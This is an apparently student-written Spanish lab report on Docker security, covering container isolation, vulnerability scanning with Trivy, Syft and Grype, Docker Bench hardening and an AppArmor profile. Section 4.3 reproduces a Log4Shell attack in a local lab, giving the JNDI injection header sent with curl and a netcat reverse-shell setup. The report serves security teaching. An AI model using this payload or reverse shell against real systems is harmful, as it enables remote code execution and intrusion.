# RA2.2 · Seguridad en Docker

## 4.1. Fundamentos teóricos de seguridad en contenedores

A diferencia de una máquina virtual tradicional, un contenedor no virtualiza hardware ni ejecuta un sistema operativo completo con su propio núcleo, sino que es un **proceso aislado que comparte directamente el kernel del host**. Esta arquitectura ofrece ligereza y rendimiento, pero exige mecanismos estrictos de aislamiento en el núcleo de Linux para evitar que un compromiso dentro del contenedor afecte al anfitrión:

- **Namespaces:** Proporcionan vistas aisladas de los recursos del sistema (procesos `PID`, interfaces de red `Network`, puntos de montaje `Mount`, usuarios `User`, etc.), haciendo que cada contenedor perciba un entorno independiente.
- **Control Groups (cgroups):** Limitan y contabilizan el consumo de recursos físicos (CPU, memoria RAM, I/O de disco) para evitar ataques de denegación de servicio (DoS) entre contenedores o hacia el host.
- **Reducción de superficie de ataque (Seccomp, Capabilities y MAC):** Docker restringe las llamadas al sistema (*syscalls*) mediante perfiles `seccomp` por defecto, elimina capacidades privilegiadas de `root` (*Linux Capabilities*) y aplica controles de acceso obligatorio (*MAC*) mediante **AppArmor** o **SELinux** para impedir el acceso a rutas críticas del anfitrión.

---

## 4.2. Mirar dentro de las imágenes

### Práctica 1: Análisis de imagen vulnerable (Log4Shell)

#### 1. Construcción y escaneo de la imagen
Partiendo del repositorio oficial de la aplicación vulnerable (`christophetd/log4shell-vulnerable-app`), se construye la imagen Docker local bajo el nombre `vulnerable-log4j` y se analiza mediante **Trivy** filtrando por vulnerabilidades de severidad alta y crítica:

```bash
git clone https://github.com/christophetd/log4shell-vulnerable-app.git
cd log4shell-vulnerable-app
docker build -t vulnerable-log4j .
trivy image --severity HIGH,CRITICAL vulnerable-log4j
```

![Resumen de vulnerabilidades en vulnerable-log4j](4_2_1_trivy_resumen.png)

![Detalle de CVE-2021-44228 en Trivy](4_2_1_trivy_log4shell.png)

#### 2. Análisis técnico de los hallazgos

- **¿Aparece la vulnerabilidad que esperabas?**
  Sí. En el análisis de dependencias Java (`app/spring-boot-application.jar`) se identifica la librería **`org.apache.logging.log4j:log4j-core`** en su versión **`2.14.1`**, afectada por la vulnerabilidad crítica **`CVE-2021-44228` (Log4Shell)**, que permite la ejecución remota de código (RCE) mediante inyección JNDI en los registros. Trivy indica que el fallo cuenta con parche disponible a partir de las versiones `2.15.0` (y `2.17.0` para corregir fallos derivados como `CVE-2021-45046` y `CVE-2021-45105`).

- **¿Qué más sale en el análisis?**
  - **Sistema operativo base obsoleto (`alpine 3.8.2`):** Trivy advierte que esta distribución ha alcanzado el fin de su ciclo de vida (*End of Life*) y ya no recibe actualizaciones de seguridad. Como consecuencia, presenta 41 vulnerabilidades `HIGH` y 8 `CRITICAL` (49 en total) en paquetes base como `openjdk8` (múltiples fallos en JNDI, Scripting y Serialización), `musl` (`CVE-2019-14697`) y `libbz2` (`CVE-2019-12900`).
  - **Otras vulnerabilidades críticas en el ecosistema Java:** Además de Log4j, la aplicación contiene dependencias desactualizadas con fallos críticos de ejecución remota de código (66 en total), destacando **Spring4Shell** (`CVE-2022-22965` en `spring-beans` y `spring-webmvc`), deserialización insegura en **SnakeYAML** (`CVE-2022-1471`), fallos críticos en **Apache Tomcat** embebido (`tomcat-embed-core`, como `CVE-2025-24813`) y vulnerabilidades en **Jackson** (`jackson-databind`).

---

### Práctica 2: Análisis de imagen antigua de WordPress
Se selecciona la imagen `wordpress:4.7.0` al tratarse de una versión obsoleta sin soporte oficial (publicada en diciembre de 2016), lo que permite observar la acumulación de vulnerabilidades conocidas tanto en el CMS como en el entorno PHP/Debian subyacente:

```bash
docker pull wordpress:4.7.0
trivy image --severity CRITICAL wordpress:4.7.0
```

![Escaneo de vulnerabilidades críticas en WordPress 4.7.0](4_2_2_wordpress_trivy.png)

#### Análisis técnico
El escaneo revela un total de **125 vulnerabilidades críticas** tanto en paquetes del sistema operativo base (`debian 8.6`, versión sin soporte de seguridad) como `openssl`, `glibc`, `libxml2` y `curl`, como en el propio intérprete PHP y el núcleo de WordPress 4.7.0 (incluyendo fallos históricos de inyección SQL, XSS y ejecución remota de código en la API REST). Esto evidencia el riesgo de desplegar imágenes fijadas a etiquetas antiguas sin auditoría previa.

---

### Práctica 3: Generación de SBOM y comparación de escáneres
En lugar de analizar la imagen directamente, primero se genera un inventario estructurado de todos sus paquetes y dependencias (**SBOM** - *Software Bill of Materials*) en formato **CycloneDX** utilizando **Syft** (catalogando 104 paquetes y 812 archivos), y posteriormente se audita ese mismo archivo JSON con dos motores distintos (**Grype** y **Trivy**):

```bash
syft vulnerable-log4j -o cyclonedx-json > sbom-log4j.json
head -n 20 sbom-log4j.json
```

![Generación del archivo SBOM con Syft](4_2_3_syft_sbom.png)

```bash
grype sbom:./sbom-log4j.json | head -n 25
trivy sbom ./sbom-log4j.json
```

![Análisis del SBOM con Grype detectando 595 coincidencias](4_2_3_grype_sbom.png)

#### Comparación entre herramientas
- **Aporte del enfoque SBOM:** Desacopla la generación del inventario del análisis de vulnerabilidades, permitiendo auditar un mismo listado de dependencias en el futuro ante nuevos CVEs sin necesidad de volver a descargar o construir la imagen Docker.
- **Diferencias entre Grype y Trivy:**
  - **Volumen y granularidad:** Grype reporta **595 coincidencias** (`50 critical, 169 high, 238 medium, 138 low`) porque evalúa múltiples identificadores de aviso por paquete (tanto `GHSA` de GitHub Advisories como `CVE` de NVD) de forma individual, mientras que Trivy consolida los resultados en **204 vulnerabilidades únicas** (`80` en Alpine y `124` en Java) separando claramente el sistema operativo base de los artefactos `.jar`.
  - **Métricas adicionales:** Grype incorpora de serie el índice **EPSS** (*Exploit Prediction Scoring System*, probabilidad de explotación real) y una puntuación de riesgo (`RISK`), mientras que Trivy prioriza una vista resumida por capas de imagen.

---

## 4.3. Demostrar que el fallo es real (Explotación de Log4Shell)

### 1. Funcionamiento técnico de la vulnerabilidad (CVE-2021-44228)
**Log4Shell** reside en la función de búsqueda (*Message Lookup Substitution*) de **Apache Log4j 2** (versiones `2.0-beta9` a `2.14.1`). Cuando la aplicación registra una cadena controlada por el usuario que contiene una expresión `${jndi:...}`, Log4j interpreta dicha sintaxis y realiza una consulta a través de la interfaz **JNDI** (*Java Naming and Directory Interface*) hacia un servidor externo (LDAP, RMI o DNS).

Si el servidor LDAP controlado por el atacante responde con una referencia a una clase Java remota (`Exploit.class`) y el entorno ejecuta una versión vulnerable de Java (en este caso **OpenJDK `1.8.0_181`**, donde `trustURLCodebase` no bloqueaba la carga remota por defecto), la JVM descarga y ejecuta automáticamente el bloque estático de dicha clase, logrando **Ejecución Remota de Código (RCE)**.

### 2. Desarrollo de la explotación en laboratorio
1. **Despliegue de la víctima:** Se inicia el contenedor vulnerable exponiendo el puerto `8080`:
   ```bash
   docker run --rm -p 8080:8080 --name victima vulnerable-log4j
   ```
2. **Preparación de la infraestructura maliciosa y envío del payload:** Se compila una clase `Exploit.java` compatible con Java 8 (`--release 8`) que invoca `/bin/sh` y abre una conexión inversa mediante `nc` hacia la IP del host (`172.17.0.1:9001`). Se levantan el servidor LDAP (`1389`), el servidor HTTP (`8000`) y el listener `nc -lvnp 9001`, y se envía la cabecera maliciosa `X-Api-Version` mediante `curl`:
   ```bash
   curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://172.17.0.1:1389/a}'
   ```

![Envío del payload malicioso mediante curl](4_3_exploit_curl.png)

![Servidor LDAP/HTTP sirviendo Exploit.class al contenedor víctima](4_3_exploit_servidores.png)

3. **Confirmación de RCE:** El contenedor (`172.17.0.2`) descarga `Exploit.class` (`HTTP 200`) y devuelve una shell interactiva como `root` dentro del contenedor:

![Shell inversa obtenida en Netcat demostrando RCE como root](4_3_exploit_rce.png)

### 3. Análisis de alcance, aislamiento y mitigación

- **¿Hasta dónde llegaría un atacante?**
  El atacante obtiene ejecución arbitraria de comandos dentro del contenedor bajo el usuario que ejecuta la aplicación (`uid=0(root)`). Esto le permite leer variables de entorno (donde suelen guardarse contraseñas o claves API), modificar archivos internos, instalar herramientas y utilizar el contenedor comprometido como pivote hacia otros servicios de la red interna de Docker.

- **¿Qué papel juega el aislamiento del contenedor?**
  Los **Namespaces** (`PID`, `Mount`, `Network`) y **Cgroups** del kernel confinan al atacante dentro del contenedor, impidiéndole ver los procesos o el sistema de archivos del anfitrión. Sin embargo, al ejecutarse como `root` interno, si existieran malas configuraciones en el despliegue (como `--privileged` o el montaje de `/var/run/docker.sock`), el atacante podría escalar privilegios y escapar hacia el host (*container breakout*).

- **¿Qué lo habría evitado o frenado?**
  1. Actualizar `log4j-core` a la versión **`2.17.0`** o superior.
  2. Desactivar las búsquedas de mensajes JNDI en tiempo de ejecución (`-Dlog4j2.formatMsgNoLookups=true`).
  3. Ejecutar el proceso dentro del contenedor con un usuario sin privilegios (`USER appuser`), montar el sistema de archivos en modo solo lectura (`--read-only`) y restringir mediante firewall el tráfico saliente hacia servidores LDAP externos.

---

## 4.4. Auditar el host (Docker Bench for Security)

### 1. Auditoría inicial
Se ejecuta la herramienta **Docker Bench for Security** para evaluar la configuración del host y del demonio Docker frente a las buenas prácticas del estándar *CIS Docker Benchmark*:

```bash
git clone https://github.com/docker/docker-bench-security.git
cd docker-bench-security
sudo bash docker-bench-security.sh
```

![Resultados iniciales de Docker Bench mostrando advertencias WARN](4_4_bench_antes.jpeg)

### 2. Análisis de riesgos y remediación aplicada
En la sección *2 - Docker daemon configuration*, la auditoría señala varias advertencias `[WARN]`:
- **2.2 Ensure network traffic is restricted between containers on the default bridge (`--icc=false`):** Permite por defecto que todos los contenedores en la red `bridge` se comuniquen libremente entre sí, facilitando el movimiento lateral si uno resulta comprometido.
- **2.14 Ensure containers are restricted from acquiring new privileges (`no-new-privileges`):** Sin esta restricción, un proceso comprometido puede elevar privilegios mediante binarios `setuid`/`setgid`.
- **2.15 Ensure live restore is enabled (`live-restore`):** Permite mantener los contenedores activos ante reinicios o actualizaciones del demonio Docker, mejorando la disponibilidad.

Se crea el archivo `/etc/docker/daemon.json` aplicando estas medidas junto con la rotación de logs y se reinicia el servicio:

```bash
sudo tee /etc/docker/daemon.json <<EOF
{
  "icc": false,
  "no-new-privileges": true,
  "live-restore": true,
  "log-driver": "json-file",
  "log-opts": {
    "max-size": "10m",
    "max-file": "3"
  }
}
EOF
sudo systemctl restart docker
sudo bash docker-bench-security.sh
```

![Nueva ejecución de Docker Bench tras aplicar medidas de hardening](4_4_bench_despues.png.png)

Al repetir la auditoría, los controles **2.2**, **2.14** y **2.15** pasan de `[WARN]` a `[PASS]`, endureciendo la configuración global del motor Docker.

---

## 4.5. Encerrar un contenedor con AppArmor

### 1. Creación y carga del perfil personalizado
Se diseña un perfil estricto de AppArmor en `/etc/apparmor.d/docker-no-write` que permite la operación habitual de red y archivos, pero prohíbe explícitamente la escritura en `/tmp` y la lectura de `/etc/shadow`:

```bash
sudo tee /etc/apparmor.d/docker-no-write <<EOF
#include <tunables/global>

profile docker-no-write flags=(attach_disconnected,mediate_deleted) {
  #include <abstractions/base>

  network,
  capability,
  file,
  umount,

  deny /tmp/** w,
  deny /etc/shadow r,
}
EOF

sudo apparmor_parser -r -W /etc/apparmor.d/docker-no-write
sudo aa-status | grep docker-no-write
```

![Perfil personalizado de AppArmor cargado en modo enforce](4_5_apparmor_perfil.png)

### 2. Validación del bloqueo en ejecución
Se despliega un contenedor Alpine aplicando el perfil mediante `--security-opt` y se comprueba el bloqueo al intentar crear un archivo en `/tmp`:

```bash
docker run --rm -it --security-opt "apparmor=docker-no-write" alpine sh
touch /tmp/prueba.txt
```

![Bloqueo efectivo (Permission denied) al intentar escribir en /tmp](4_5_apparmor_bloqueo.png)

El kernel intercepta la llamada al sistema de escritura y devuelve `Permission denied`, demostrando que el control de acceso obligatorio (MAC) restringe las acciones del contenedor incluso operando como `root` interno.